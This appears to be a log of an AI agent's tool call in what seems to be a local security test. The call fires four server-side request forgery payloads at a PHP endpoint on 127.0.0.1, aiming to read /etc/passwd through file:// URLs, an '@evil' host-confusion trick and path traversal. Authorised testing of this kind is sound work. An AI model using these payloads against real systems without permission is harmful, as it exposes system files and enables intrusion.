# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":4,"fuzztag":true,"max-requests":4,"packet":"POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nurl={{params(u)}}","variables":{"u":["file%3A%2F%2F127.0.0.1%3A4455%2Fetc%2Fpasswd","file%3A%2F%2Flocalhost%3A4455%2Fetc%2Fpasswd","http%3A%2F%2F127.0.0.1%3A4455%40evil%2F..%2F..%2F..%2Fetc%2Fpasswd","http%3A%2F%2F127.0.0.1%3A4455%2F..%2F..%2F..%2Fetc%2Fpasswd"]}},"identifier":"ssrf_port_bypass"}
```

